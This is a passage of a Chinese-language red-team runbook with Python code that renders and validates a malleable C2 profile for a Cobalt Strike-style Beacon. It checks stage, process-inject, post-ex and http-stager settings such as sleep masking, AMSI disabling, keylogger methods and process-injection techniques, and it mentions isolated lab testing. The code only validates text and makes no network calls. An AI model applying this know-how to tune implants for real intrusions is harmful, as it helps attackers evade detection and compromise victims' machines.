# profile_inject_builder.py 第 11/14 段：轻量块结构解析
def parse_profile(tokens: list[Token]) -> tuple[list[Node], list[Issue]]:
    """按“语句 ;”与“块 { ... }”两种形式建树；返回顶层节点与结构问题列表。"""
    issues: list[Issue] = []
    pos = 0

    def parse_items(open_line: int | None) -> list[Node]:
        """递归解析一个块内或顶层的项列表；open_line 为 None 表示顶层。"""
        nonlocal pos
        items: list[Node] = []
        while pos < len(tokens):
            tok = tokens[pos]
            # 遇到 }：块内则结束当前层；顶层则报多余右花括号后继续。
            if tok.kind == "rbrace":
                pos += 1
                if open_line is None:
                    issues.append(Issue("ERROR", tok.line, "unexpected '}' without matching '{'"))
                    continue
                return items
            # 句首不能是分号、左花括号或字符串，否则没有可解析的关键字。
            if tok.kind in ("semi", "lbrace"):
                issues.append(Issue("ERROR", tok.line, f"unexpected '{tok.text}'; expected a statement or block keyword"))
                pos += 1
                continue
            if tok.kind == "string":
                issues.append(Issue("ERROR", tok.line, "string literal cannot start a statement; expected a keyword"))
                pos += 1
                continue
            keyword, kw_line = tok.text, tok.line
            pos += 1
            args: list[Token] = []
            children: list[Node] | None = None
            closed = False
            # 读取关键字后的参数，直到 ;（语句）或 {（块）为止。
            while pos < len(tokens):
                t = tokens[pos]
                if t.kind == "semi":
                    pos += 1
                    closed = True
                    break
                if t.kind == "lbrace":
                    pos += 1
                    children = parse_items(kw_line)
                    closed = True
                    break
                if t.kind == "rbrace":
                    # 语句未写分号就遇到块结束：报错但不吞掉 }，留给外层关闭块。
                    issues.append(Issue("ERROR", kw_line, f"statement '{keyword}' is missing ';' before '}}'"))
                    closed = True
                    break
                if t.kind == "word":
                    # set 的第一个参数是选项名（裸词）允许；其余裸词视为漏分号或漏引号。
                    if keyword == "set" and not args:
                        args.append(t)
                        pos += 1
                        continue
                    issues.append(Issue("ERROR", t.line, f"unexpected bare word '{t.text}' in '{keyword}' statement; values must be double-quoted and previous statement may miss ';'"))
                    closed = True
                    break
                args.append(t)
                pos += 1
            if not closed:
                issues.append(Issue("ERROR", kw_line, f"statement '{keyword}' is missing ';' at end of profile"))
            # 有子块则生成 block 节点；块关键字前不应有参数（通常是上一行漏分号）。
            if children is not None:
                if args:
                    issues.append(Issue("ERROR", kw_line, f"block '{keyword}' has arguments before '{{'; previous statement may miss ';'"))
                items.append(Node("block", keyword, kw_line, args, children))
            else:
                items.append(Node("stmt", keyword, kw_line, args, []))
        # 到达文件末尾仍处于块内，报告未闭合。
        if open_line is not None:
            issues.append(Issue("ERROR", open_line, f"unterminated block opened at line {open_line}: missing '}}'"))
        return items

    nodes = parse_items(None)
    return nodes, issues
```
条件：输入为第 10 段返回的记号列表；只建树不执行；语法错误按 `ERROR` 返回，由 `validate_profile` 汇总后退出 3。
检测/噪声：无独立行为，随结构校验触发；不写文件、不联网。

### 12. 块级校验：`set` 键名辅助、`stage` 与 `process-inject`

本段实现校验辅助函数与 `stage`、`process-inject` 两个块的语义检查：核对必需键与已知键、布尔字面量、正整数、`transform` 允许语句和 `execute` 入口候选，并识别清单行简写 `smart_inject` 等错误键名。检查只读取解析树，不修改 profile 文本。

```python
# profile_inject_builder.py 第 12/14 段：块级校验：set 键名辅助、stage 与 process-inject
# 明确错误拼写提示：键名不在 known 中时，先看这里是否给出更具体的修正建议。
WRONG_KEY_HINTS = {"smart_inject": "key 'smart_inject' in {label} is not a documented key; use 'smartinject' (no underscore)"}
# execute 公开支持的注入入口；thread 起始地址字符串为可选参数，无参表示直接调用该入口。
EXECUTE_TECHNIQUES = {"CreateThread", "CreateRemoteThread", "NtQueueApcThread",
                      "NtQueueApcThread-s", "SetThreadContext", "RtlCreateUserThread"}


def collect_set_values(block: Node, required: set[str], known: set[str], label: str,
                       issues: list[Issue]) -> dict[str, tuple[str, int]]:
    """收集块内 set 语句为 {键: (值, 行号)}，检查必需键、重复键、错误拼写与未知键。"""
    entries: dict[str, tuple[str, int]] = {}
    for child in block.children:
        # 非 set 语句（stringw、prepend、CreateThread 等）由各块自己的检查函数处理。
        if child.kind != "stmt" or child.keyword != "set":
            continue
        # set 必须是“选项名裸词 + 双引号字符串值”两个参数，否则语法不符合 profile 规则。
        if len(child.args) != 2 or child.args[0].kind != "word" or child.args[1].kind != "string":
            issues.append(Issue("ERROR", child.line, f"'set' in {label} requires an option name and one double-quoted value"))
            continue
        key, value = child.args[0].text, child.args[1].text
        # 同块重复 set 属于配置歧义：只给 WARN 并保留后值，与多数解析器行为一致。
        if key in entries:
            issues.append(Issue("WARN", child.line, f"duplicate 'set {key}' in {label}; last value is kept by this checker"))
        entries[key] = (value, child.line)
        # 先给错误简写更具体的提示，再对未知键给 WARN 提示核对拼写，不阻断版本新增键。
        if key in WRONG_KEY_HINTS:
            issues.append(Issue("ERROR", child.line, WRONG_KEY_HINTS[key].format(label=label)))
        elif key not in known:
            issues.append(Issue("WARN", child.line, f"unchecked option 'set {key}' in {label}; verify spelling with licensed docs and c2lint"))
    # 必需键缺失直接报错：例如 stage 缺 sleep_mask 说明骨架不完整。
    for key in sorted(required):
        if key not in entries:
            issues.append(Issue("ERROR", block.line, f"{label} requires 'set {key} \"...\";'"))
    return entries

def check_bool(entries: dict[str, tuple[str, int]], key: str, label: str, issues: list[Issue]) -> None:
    """校验布尔型 set 值必须是小写字符串 "true" 或 "false"。"""
    if key not in entries:
        return
    value, line = entries[key]
    # profile 的布尔选项是字符串字面量，不接受 0/1/True/FALSE 等其他形式。
    if value not in ("true", "false"):
        issues.append(Issue("ERROR", line, f"'set {key}' in {label} must be \"true\" or \"false\", got '{value}'"))

def check_positive_int(entries: dict[str, tuple[str, int]], key: str, label: str, issues: list[Issue]) -> None:
    """校验正整数字符串；用于 min_alloc 等以双引号包裹的数值选项。"""
    if key not in entries:
        return
    value, line = entries[key]
    # 只接受十进制数字且大于 0；0 或负数在注入分配上没有意义，按错误处理。
    if not re.fullmatch(r"[0-9]+", value) or int(value) <= 0:
        issues.append(Issue("ERROR", line, f"'set {key}' in {label} must be a positive integer in double quotes, got '{value}'"))

def check_transform(block: Node, allowed: set[str], label: str, issues: list[Issue],
                    forbidden: dict[str, str] | None = None) -> None:
    """检查 transform-x86/x64 块内的语句；allowed 为允许命令，forbidden 给专门错误提示。"""
    count = 0
    for child in block.children:
        # transform 块只放语句，嵌套块一律报错。
        if child.kind != "stmt":
            issues.append(Issue("ERROR", child.line, f"nested block '{child.keyword}' is not allowed inside {label}"))
            continue
        if child.keyword in allowed:
            # prepend/append/strrep 都需要且只需要一个双引号字符串参数。
            if len(child.args) != 1 or child.args[0].kind != "string":
                issues.append(Issue("ERROR", child.line, f"'{child.keyword}' in {label} requires exactly one double-quoted argument"))
            count += 1
        elif forbidden and child.keyword in forbidden:
            issues.append(Issue("ERROR", child.line, forbidden[child.keyword]))
        else:
            issues.append(Issue("ERROR", child.line, f"'{child.keyword}' is not allowed inside {label}; allowed: {', '.join(sorted(allowed))}"))
    # 空 transform 块不改变内容，给 WARN 提醒可能遗漏填充/替换意图。
    if count == 0:
        issues.append(Issue("WARN", block.line, f"{label} has no transform statements"))

def check_execute(block: Node, issues: list[Issue]) -> None:
    """检查 execute 块：至少一个候选入口、只含语句、可选参数符合 module!function+0x## 形式。"""
    count = 0
    for child in block.children:
        if child.kind != "stmt":
            issues.append(Issue("ERROR", child.line, f"nested block '{child.keyword}' is not allowed inside execute"))
            continue
        count += 1
        # 不在公开文档列表中的入口给 WARN，不直接否定新版本新增技术。
        if child.keyword not in EXECUTE_TECHNIQUES:
            issues.append(Issue("WARN", child.line, f"unchecked execute technique '{child.keyword}'; verify against licensed docs and c2lint"))
        # 入口至多带一个字符串参数（伪装线程起始地址），多于一个或非字符串均报错。
        if len(child.args) > 1 or any(arg.kind != "string" for arg in child.args):
            issues.append(Issue("ERROR", child.line, f"'{child.keyword}' accepts zero or one double-quoted thread-start hint"))
        elif len(child.args) == 1 and not THREAD_START_RE.fullmatch(child.args[0].text):
            issues.append(Issue("ERROR", child.line, f"thread-start hint must look like 'module!function+0x17', got '{child.args[0].text}'"))
    # execute 为空时 Beacon 没有可尝试的注入入口，按错误处理。
    if count == 0:
        issues.append(Issue("ERROR", block.line, "execute block must list at least one injection technique"))

def check_stage(block: Node, issues: list[Issue]) -> None:
    """检查 stage 块：必需 set 键、布尔值、compile_time、stringw 与两个 transform 块。"""
    label = "stage"
    known = {
        "sleep_mask", "userwx", "cleanup", "obfuscate", "stomppe", "compile_time",
        "allocator", "checksum", "entry_point", "image_size_x86", "image_size_x64",
        "name", "rich_header", "magic_mz_x86", "magic_mz_x64", "magic_pe",
        "module_x86", "module_x64", "smartinject", "syscall_method",
    }
    required = {"sleep_mask", "userwx", "cleanup", "obfuscate", "stomppe", "compile_time"}
    entries = collect_set_values(block, required, known, label, issues)
    # 布尔选项逐项检查，字符串值必须是 true/false。
    for key in ("sleep_mask", "userwx", "cleanup", "obfuscate", "stomppe", "smartinject"):
        check_bool(entries, key, label, issues)
    # stage.allocator 与 process-inject.allocator 取值集合不同，单独校验。
    if "allocator" in entries:
        value, line = entries["allocator"]
        if value not in ("HeapAlloc", "MapViewOfFile", "VirtualAlloc"):
            issues.append(Issue("ERROR", line, f"stage allocator must be HeapAlloc/MapViewOfFile/VirtualAlloc, got '{value}'"))
    # syscall_method 只做提示性检查，不同 4.x 版本支持情况不同。
    if "syscall_method" in entries:
        value, line = entries["syscall_method"]
        if value not in ("None", "Direct", "Indirect"):
            issues.append(Issue("WARN", line, f"unchecked stage syscall_method '{value}'; documented values are None/Direct/Indirect"))
    # compile_time 采用公开 profile 的日期格式，避免写入随意字符串。
    if "compile_time" in entries:
        value, line = entries["compile_time"]
        if not COMPILE_TIME_RE.fullmatch(value):
            issues.append(Issue("ERROR", line, f"compile_time must look like '01 Jan 2020 00:00:00', got '{value}'"))
    stringw_count = 0
    seen_transforms: set[str] = set()
    for child in block.children:
        if child.kind == "stmt":
            if child.keyword == "set":
                continue
            if child.keyword == "stringw":
                # stringw 是向 DLL 写入字符串的语句，恰好需要一个双引号参数。
                if len(child.args) != 1 or child.args[0].kind != "string":
                    issues.append(Issue("ERROR", child.line, "'stringw' requires exactly one double-quoted string"))
                stringw_count += 1
            else:
                issues.append(Issue("ERROR", child.line, f"unexpected statement '{child.keyword}' in stage"))
            continue
        if child.keyword in ("transform-x86", "transform-x64"):
            seen_transforms.add(child.keyword)
            # stage 的 transform 支持 prepend/append/strrep 三种命令。
            check_transform(child, {"prepend", "append", "strrep"}, f"stage.{child.keyword}", issues)
        else:
            issues.append(Issue("ERROR", child.line, f"unexpected block '{child.keyword}' inside stage"))
    # 骨架必须含 stringw 以及两个架构的 transform 块，缺一即报错。
    if stringw_count == 0:
        issues.append(Issue("ERROR", block.line, "stage requires at least one 'stringw \"...\";' statement"))
    for tag in ("transform-x86", "transform-x64"):
        if tag not in seen_transforms:
            issues.append(Issue("ERROR", block.line, f"stage requires a {tag} {{ ... }} block"))

def check_process_inject(block: Node, issues: list[Issue]) -> None:
    """检查 process-inject 块：分配器、min_alloc、页权限、transform 限制与 execute 入口。"""
    label = "process-inject"
    known = {"allocator", "min_alloc", "startrwx", "userwx", "bof_allocator", "bof_reuse_memory"}
    required = {"allocator", "min_alloc", "startrwx", "userwx"}
    entries = collect_set_values(block, required, known, label, issues)
    # 分配器只接受公开列出的两个取值；NtMapViewOfSection 仅同架构注入。
    if "allocator" in entries:
        value, line = entries["allocator"]
        if value not in ALLOWED_ALLOCATORS:
            issues.append(Issue("ERROR", line, f"process-inject allocator must be one of {', '.join(ALLOWED_ALLOCATORS)}, got '{value}'"))
    # min_alloc 必须是正整数字符串；startrwx/userwx/bof_reuse_memory 为布尔字符串。
    check_positive_int(entries, "min_alloc", label, issues)
    for key in ("startrwx", "userwx", "bof_reuse_memory"):
        check_bool(entries, key, label, issues)
    if "bof_allocator" in entries:
        value, line = entries["bof_allocator"]
        if value not in ("VirtualAlloc", "MapViewOfFile", "HeapAlloc"):
            issues.append(Issue("WARN", line, f"unchecked bof_allocator '{value}'; documented values are VirtualAlloc/MapViewOfFile/HeapAlloc"))
    seen: set[str] = set()
    for child in block.children:
        if child.kind == "stmt":
            if child.keyword == "set":
                continue
            issues.append(Issue("ERROR", child.line, f"unexpected statement '{child.keyword}' in process-inject"))
            continue
        if child.keyword in ("transform-x86", "transform-x64"):
            seen.add(child.keyword)
            # process-inject 的 transform 只支持 prepend/append；strrep 给出专门错误提示。
            check_transform(
                child,
                {"prepend", "append"},
                f"process-inject.{child.keyword}",
                issues,
                forbidden={"strrep": "'strrep' is not supported in process-inject transforms; only prepend/append are allowed"},
            )
        elif child.keyword == "execute":
            seen.add("execute")
            check_execute(child, issues)
        else:
            issues.append(Issue("ERROR", child.line, f"unexpected block '{child.keyword}' inside process-inject"))
    # 两个架构的 transform 与 execute 都是骨架必需部分。
    for tag in ("transform-x86", "transform-x64", "execute"):
        if tag not in seen:
            issues.append(Issue("ERROR", block.line, f"process-inject requires a {tag} block"))
```
条件：输入为第 11 段解析出的 `stage` 或 `process-inject` 节点；纯内存校验，不修改 profile；返回的 `Issue` 由第 13 段 `validate_profile` 汇总，存在 `ERROR` 时退出 3。
检测/噪声：无独立行为，随结构校验触发；只检查配置文本的键名与取值，不加载或执行任何注入技术。

### 13. 块级校验：`post-ex`、`http-stager` 与顶层汇总

本段完成剩余两个块的语义检查并实现 `validate_profile` 汇总：`post-ex` 核对 `spawnto` 长度/字符、布尔项、`keylogger`、`thread_hint` 拼写与格式；`http-stager` 核对 URI、`client`/`server` 与只允许 `prepend`/`append`/`print` 的 `output`；顶层要求四个块各出现一次，并对 `http-get`/`http-post` 等范围外块给 `WARN` 便于与 R-C2X-13 合并后复检。

```python
# profile_inject_builder.py 第 13/14 段：块级校验：post-ex、http-stager 与顶层汇总
def check_post_ex(block: Node, issues: list[Issue]) -> None:
    """检查 post-ex 块：spawnto、布尔项、keylogger、thread_hint 与未知语句/块。"""
    label = "post-ex"
    known = {
        "spawnto_x86", "spawnto_x64", "obfuscate", "smartinject", "amsi_disable",
        "keylogger", "thread_hint", "threadhint", "pipename", "cleanup",
    }
    required = {"spawnto_x86", "spawnto_x64", "obfuscate", "smartinject", "amsi_disable", "keylogger"}
    entries = collect_set_values(block, required, known, label, issues)
    for key in ("spawnto_x86", "spawnto_x64"):
        if key not in entries:
            continue
        value, line = entries[key]
        # 复检渲染后的 spawnto 字符串：非空、≤63 字符、含 .exe、无控制字符与 profile 结构字符。
        bad_chars = any(ch in value for ch in ('"', ";", "{", "}", "#", "\n", "\r", "\t")) or any(ord(ch) < 0x20 for ch in value)
        if not value.strip() or len(value) > MAX_SPAWNTO_CHARS or ".exe" not in value.lower() or bad_chars:
            issues.append(Issue("ERROR", line, f"post-ex {key} must be an .exe path of 1-{MAX_SPAWNTO_CHARS} chars without unsafe characters, got '{value}'"))
    # 布尔选项与可选 cleanup 都必须是字符串 true/false。
    for key in ("obfuscate", "smartinject", "amsi_disable", "cleanup"):
        check_bool(entries, key, label, issues)
    if "keylogger" in entries:
        value, line = entries["keylogger"]
        if value not in ("GetAsyncKeyState", "SetWindowsHookEx"):
            issues.append(Issue("WARN", line, f"unchecked post-ex keylogger '{value}'; documented values are GetAsyncKeyState and SetWindowsHookEx"))
    # thread_hint 与 threadhint 二选一：本卡以 thread_hint 为准，archived 写法给 WARN，缺失报 ERROR。
    hint_keys = [key for key in ("thread_hint", "threadhint") if key in entries]
    if not hint_keys:
        issues.append(Issue("ERROR", block.line, "post-ex requires 'set thread_hint \"module!function+0x##\";'"))
    for key in hint_keys:
        value, line = entries[key]
        if not THREAD_START_RE.fullmatch(value):
            issues.append(Issue("ERROR", line, f"post-ex {key} must look like 'module!function+0x17', got '{value}'"))
    if "threadhint" in entries:
        issues.append(Issue("WARN", entries["threadhint"][1], "post-ex uses 'threadhint' (archived profile spelling); this card's key is 'thread_hint'; verify with c2lint"))
    # post-ex 只允许 set 语句，其他语句或嵌套块按错误处理。
    for child in block.children:
        if child.kind == "stmt" and child.keyword == "set":
            continue
        kind_text = "statement" if child.kind == "stmt" else "block"
        issues.append(Issue("ERROR", child.line, f"unexpected {kind_text} '{child.keyword}' in post-ex"))


def check_stager_output(block: Node, issues: list[Issue]) -> None:
    """检查 http-stager.server.output：只允许 prepend/append 与终止语句 print，禁用数据变换。"""
    data_transforms = {"mask", "base64", "base64url", "netbios", "netbiosu"}
    count = 0
    has_print = False
    for child in block.children:
        if child.kind != "stmt":
            issues.append(Issue("ERROR", child.line, "nested block is not allowed in http-stager.server.output"))
            continue
        count += 1
        if child.keyword == "print":
            if child.args:
                issues.append(Issue("ERROR", child.line, "'print' takes no arguments"))
            has_print = True
        elif child.keyword in ("prepend", "append"):
            # prepend/append 需要一个双引号字符串，作为 stage 字节的前后包裹。
            if len(child.args) != 1 or child.args[0].kind != "string":
                issues.append(Issue("ERROR", child.line, f"'{child.keyword}' in http-stager output requires one double-quoted string"))
        elif child.keyword in data_transforms:
            issues.append(Issue("ERROR", child.line, f"'{child.keyword}' is a data transform and is not supported in http-stager output; use prepend/append/print"))
        elif child.keyword in ("header", "parameter", "uri-append"):
            issues.append(Issue("ERROR", child.line, f"'{child.keyword}' is not valid in http-stager.server.output; only prepend/append/print"))
        else:
            issues.append(Issue("WARN", child.line, f"unchecked statement '{child.keyword}' in http-stager.server.output"))
    # 输出块不能为空，且必须以 print 结束才能把 stage 放进响应体。
    if count == 0:
        issues.append(Issue("ERROR", block.line, "http-stager.server.output is empty"))
    elif not has_print:
        issues.append(Issue("ERROR", block.line, "http-stager.server.output must terminate with 'print'"))


def check_http_stager(block: Node, issues: list[Issue]) -> None:
    """检查 http-stager 块：uri_x86/uri_x64 格式、client 与 server 块及其内容。"""
    label = "http-stager"
    entries = collect_set_values(block, {"uri_x86", "uri_x64"}, {"uri_x86", "uri_x64"}, label, issues)
    for key in ("uri_x86", "uri_x64"):
        if key not in entries:
            continue
        value, line = entries[key]
        # 渲染后的路径必须是合法 URI：/ 开头、仅允许字符集、无查询串/片段/空格/连续 //。
        if not value.startswith("/") or "?" in value or "#" in value or " " in value or "//" in value or not URI_RE.fullmatch(value):
            issues.append(Issue("ERROR", line, f"http-stager {key} must be a valid URI starting with '/', got '{value}'"))
    if "uri_x86" in entries and "uri_x64" in entries and entries["uri_x86"][0] == entries["uri_x64"][0]:
        issues.append(Issue("WARN", entries["uri_x64"][1], "http-stager uri_x86 and uri_x64 are identical; verify c2lint accepts shared staging path"))
    seen_client = False
    seen_server = False
    for child in block.children:
        if child.kind == "stmt":
            if child.keyword != "set":
                issues.append(Issue("ERROR", child.line, f"unexpected statement '{child.keyword}' in http-stager"))
            continue
        if child.keyword == "client":
            if seen_client:
                issues.append(Issue("ERROR", child.line, "duplicate client block in http-stager"))
            seen_client = True
            for item in child.children:
                if item.kind != "stmt":
                    issues.append(Issue("ERROR", item.line, "nested block is not allowed in http-stager.client"))
                elif item.keyword in ("header", "parameter"):
                    # client 的 header/parameter 都是“名称 值”两个双引号字符串。
                    if len(item.args) != 2 or any(arg.kind != "string" for arg in item.args):
                        issues.append(Issue("ERROR", item.line, f"'{item.keyword}' in http-stager.client requires a name and a value string"))
                else:
                    issues.append(Issue("ERROR", item.line, f"unexpected statement '{item.keyword}' in http-stager.client; allowed: header, parameter"))
        elif child.keyword == "server":
            if seen_server:
                issues.append(Issue("ERROR", child.line, "duplicate server block in http-stager"))
            seen_server = True
            for item in child.children:
                if item.kind == "stmt" and item.keyword == "header":
                    if len(item.args) != 2 or any(arg.kind != "string" for arg in item.args):
                        issues.append(Issue("ERROR", item.line, "'header' in http-stager.server requires a name and a value string"))
                elif item.kind == "block" and item.keyword == "output":
                    check_stager_output(item, issues)
                else:
                    issues.append(Issue("ERROR", item.line, f"unexpected item '{item.keyword}' in http-stager.server; allowed: header, output"))
        else:
            issues.append(Issue("ERROR", child.line, f"unexpected block '{child.keyword}' in http-stager; allowed: client, server"))
    # 骨架要求 client 与 server 都存在。
    if not seen_client:
        issues.append(Issue("ERROR", block.line, "http-stager requires a client { ... } block"))
    if not seen_server:
        issues.append(Issue("ERROR", block.line, "http-stager requires a server { ... } block"))


def validate_profile(text: str) -> list[Issue]:
    """对 profile 文本做完整轻量校验，返回按行号排序的 Issue 列表（ERROR/WARN）。"""
    tokens, issues = tokenize(text)
    nodes, parse_issues = parse_profile(tokens)
    issues.extend(parse_issues)
    # 与 R-C2X-13/91 合并后的范围外块只提示不报错，便于复检混合 profile。
    out_of_scope_blocks = {"http-get", "http-post", "http-config", "https-certificate", "http-beacon", "dns-beacon", "smb-beacon"}
    in_scope_blocks = {"http-stager", "stage", "process-inject", "post-ex"}
    known_global_sets = {"host_stage", "sample_name", "sleeptime", "sleep", "jitter", "useragent", "data_jitter", "pipename", "pipename_stager"}
    seen: dict[str, int] = {}
    for node in nodes:
        if node.kind == "stmt":
            # 顶层只允许 set 语句，且 set 需为“选项名 + 字符串值”。
            if node.keyword != "set":
                issues.append(Issue("ERROR", node.line, f"top-level statement '{node.keyword}' is not allowed"))
                continue
            if len(node.args) != 2 or node.args[0].kind != "word" or node.args[1].kind != "string":
                issues.append(Issue("ERROR", node.line, "top-level 'set' requires an option name and one double-quoted value"))
                continue
            key, value = node.args[0].text, node.args[1].text
            if key == "host_stage" and value not in ("true", "false"):
                issues.append(Issue("ERROR", node.line, "'host_stage' must be \"true\" or \"false\""))
            elif key not in known_global_sets:
                issues.append(Issue("WARN", node.line, f"unchecked global option 'set {key}'"))
            continue
        name = node.keyword
        if name not in in_scope_blocks:
            if name in out_of_scope_blocks:
                issues.append(Issue("WARN", node.line, f"block '{name}' is outside R-C2X-90 scope and is not checked"))
            else:
                issues.append(Issue("ERROR", node.line, f"unknown top-level block '{name}'"))
            continue
        if name in seen:
            issues.append(Issue("ERROR", node.line, f"duplicate top-level block '{name}' (first at line {seen[name]})"))
            continue
        seen[name] = node.line
        # 按块名分派到对应的语义检查函数。
        if name == "http-stager":
            check_http_stager(node, issues)
        elif name == "stage":
            check_stage(node, issues)
        elif name == "process-inject":
            check_process_inject(node, issues)
        else:
            check_post_ex(node, issues)
    # 四个目标块缺一不可；缺失统一在第 1 行报告便于定位。
    for name in ("http-stager", "stage", "process-inject", "post-ex"):
        if name not in seen:
            issues.append(Issue("ERROR", 1, f"missing required top-level block '{name}'"))
    issues.sort(key=lambda it: it.line)
    return issues
```
条件：输入为 `render_profile` 输出或人工编写的 profile 文本；纯内存校验，不执行 profile；`ERROR` 由主流程映射为退出 3（`E_VERIFY`），`WARN` 仅记录日志。
检测/噪声：无独立行为，随主流程校验触发；只检查文本结构，不判断 `c2lint` 的编译后体积、转换往返或 teamserver 运行时行为。

### 14. 内置自检、主流程与 `main` 入口

本段实现 `--selftest` 自检（默认骨架无 `ERROR`、能识别 `smart_inject` 与缺失 `print`、三个占位符校验函数能拒绝非法值）、`run` 主流程（解析参数 → 自检或合并配置 → 渲染 → 校验 → 可选输出到 `stdout`）与 `main` 分层异常兜底。退出码与日志遵循 D02，任何网络类行为都不在本脚本内发生。

```python
# profile_inject_builder.py 第 14/14 段：内置自检、主流程与 main 入口
def run_selftest(logger: Logger) -> int:
    """运行内置自检：默认骨架应为 0 ERROR，并能识别错误键名、缺 print 与非法占位符。"""
    checks: list[tuple[str, bool, str]] = []

    def expect_arg_error(name: str, action) -> None:
        """断言 action 抛 CardError 且退出码为 EXIT_ARG，记录 PASS/FAIL 与详情。"""
        try:
            action()
        except CardError as exc:
            checks.append((name, exc.code == EXIT_ARG, f"rc={exc.code} short={exc.short}"))
        else:
            checks.append((name, False, "expected CardError but action succeeded"))

    # 1) 默认配置渲染出的骨架应无 ERROR，允许出现 WARN。
    cfg = ProfileConfig()
    text = render_profile(cfg)
    issues = validate_profile(text)
    errs = [it for it in issues if it.level == "ERROR"]
    warns = [it for it in issues if it.level == "WARN"]
    checks.append(("default-skeleton-clean", not errs, f"errors={len(errs)} warnings={len(warns)}"))

    # 2) 把 smartinject 改成清单行简写 smart_inject 后应报错并提示正确键名。
    bad_key = text.replace('set smartinject "true";', 'set smart_inject "true";', 1)
    bad_key_errors = [it for it in validate_profile(bad_key) if it.level == "ERROR"]
    checks.append(("reject-smart_inject", any("smartinject" in it.message for it in bad_key_errors), f"errors={len(bad_key_errors)}"))

    # 3) 去掉 http-stager.server.output 的 print 应报缺少终止语句。
    no_print = text.replace("            print;\n", "", 1)
    no_print_errors = [it for it in validate_profile(no_print) if it.level == "ERROR"]
    checks.append(("reject-missing-print", any("print" in it.message for it in no_print_errors), f"errors={len(no_print_errors)}"))

    # 4) 三个占位符逻辑校验应拒绝非法输入（URI 无前导 /、分配器不在枚举、spawnto 超 63 字符）。
    expect_arg_error("reject-uri-no-slash", lambda: validate_uri("stager_uri_x86", "api/v1/stage"))
    expect_arg_error("reject-unknown-allocator", lambda: validate_allocator("VirtualAlloc"))
    expect_arg_error("reject-oversize-spawnto", lambda: validate_spawnto("C:\\" + "a" * 62 + ".exe"))

    failed = 0
    for name, ok, detail in checks:
        print(f"[{'PASS' if ok else 'FAIL'}] {name}: {detail}")
        if not ok:
            failed += 1
    print(f"selftest: {len(checks) - failed}/{len(checks)} passed")
    # 任一子项失败按 E_VERIFY(3) 返回，并由 run 写 selftest.failed 事件。
    if failed:
        logger.emit("ERROR", "selftest.failed", EXIT_VERIFY, f"selftest failed: {failed}/{len(checks)}")
        return EXIT_VERIFY
    return EXIT_OK


def run(argv: list[str], logger: Logger) -> int:
    """主流程：解析参数 → 自检或四层配置 → 渲染 → 校验 → 输出；返回 D02 退出码。"""
    opts = parse_args(argv)
    # --help 只打印用法，不读配置、不写日志、不渲染骨架。
    if opts.help:
        print(USAGE)
        return EXIT_OK
    # --selftest 使用内置默认配置，不读取外部配置文件。
    if opts.selftest:
        logger.emit("INFO", "selftest.begin", 0, "running built-in skeleton self-test")
        code = run_selftest(logger)
        if code == EXIT_OK:
            logger.emit("INFO", "selftest.ok", 0, "self-test passed")
        return code

    cfg = resolve_config(opts, logger)
    # 合并完成后才按最终 log_level 调整阈值；后续 INFO 是否输出由此决定。
    logger.set_level(cfg.log_level)
    # 只记录计数与枚举，不输出配置原文、本地路径或任何凭据。
    logger.emit(
        "INFO", "config.loaded", 0,
        f"config resolved: log_level={cfg.log_level} allocator={cfg.allocator} "
        f"sleep_mask={'true' if cfg.sleep_mask else 'false'} uri_count=2 spawnto_chars={len(cfg.spawnto_exe)}",
    )
    text = render_profile(cfg)
    logger.emit("INFO", "profile.render", 0, "profile skeleton rendered", bytes_=len(text.encode("utf-8")))
    issues = validate_profile(text)
    errors = [it for it in issues if it.level == "ERROR"]
    warnings = [it for it in issues if it.level == "WARN"]
    # 存在 ERROR 时记录首条错误并退出 3；不向 stdout 输出有问题的 profile。
    if errors:
        first = f"L{errors[0].line} {errors[0].message}"
        logger.emit("ERROR", "profile.verify", EXIT_VERIFY,
                    f"structure check failed: errors={len(errors)} warnings={len(warnings)}", err=f"E_VERIFY: {first}")
        raise CardError(EXIT_VERIFY, "E_VERIFY", f"{len(errors)} structure error(s); first: {first}")
    logger.emit("INFO", "profile.verify", 0, f"structure checks passed: errors=0 warnings={len(warnings)}")
    # WARN 逐条记录，仍返回 0；由使用者决定是否修改骨架后再送 c2lint。
    for item in warnings:
        logger.emit("WARN", "profile.warn", 0, f"L{item.line} {item.message}")
    if opts.emit_profile:
        # 输出完整 profile 文本到 stdout，日志仍留在 stderr，便于重定向与脱敏分开处理。
        data = text.encode("utf-8")
        sys.stdout.write(text)
        sys.stdout.flush()
        logger.emit("INFO", "profile.emit", 0, "profile written to stdout", bytes_=len(data))
    else:
        # 未要求输出时只打印摘要，提示使用 --emit-profile 取得文本。
        print(f"profile-ok: bytes={len(text.encode('utf-8'))} warnings={len(warnings)}; use --emit-profile to print the profile")
    return EXIT_OK


def main(argv: list[str] | None = None) -> int:
    """程序入口：创建日志器并调用 run，分层捕获受控错误与未预期异常。"""
    args = list(sys.argv if argv is None else argv)
    logger = Logger(DEFAULT_LOG_LEVEL)
    try:
        return run(args, logger)
    except CardError as exc:
        # 受控错误按 CardError 自带退出码与短码输出 fatal 日志。
        logger.emit("ERROR", "fatal", exc.code, "aborted", err=str(exc))
        return exc.code
    except Exception as exc:
        # 未预期异常不输出异常详情，避免泄漏本地路径或配置内容；只记异常类型名。
        logger.emit("ERROR", "fatal", EXIT_INTERNAL, "aborted: unexpected internal error", err=f"E_INTERNAL: {type(exc).__name__}")
        return EXIT_INTERNAL


if __name__ == "__main__":
    sys.exit(main())
```
条件：Python 3.11+ 标准库；不联网、不写磁盘；`--selftest` 只使用内置默认骨架与非法样例；`--emit-profile` 把渲染后的 profile 文本写 `stdout`，日志始终写 `stderr`。
检测/噪声：无独立行为，仅脚本自产 JSON Lines 日志与标准输出文本；不产生系统遥测，不调用 `c2lint`、teamserver 或任何网络服务。

## 预期行为与失败分支

正常链路：`python profile_inject_builder.py --selftest` 内置 6 项自检通过并退出 0 → `python profile_inject_builder.py --config cskf.json --emit-profile > "$work/inject-post.profile"` 完成四层合并、渲染与结构校验，`stderr` 依次输出 `config.loaded`、`profile.render`、`profile.verify`、`profile.emit` 且退出 0 → 在自有许可副本目录执行 `./c2lint "$work/inject-post.profile"` 打印模拟事务与 `[+]`/`[!]`/`[-]` 检查结果 → 全部 `[+]`（或已逐条评估 `[!]`/`[OPSEC]`）且无 `[-]` 后，再由 teamserver 加载；用隔离靶场监听器与测试主机观察 staging、内存、子进程与注入入口行为。

| 情况 | 表现 | 退出码 / 处理 |
| --- | --- | --- |
| `--help` | `stdout` 打印用法，不读配置、不写日志、不输出 profile | 0（`E_OK`） |
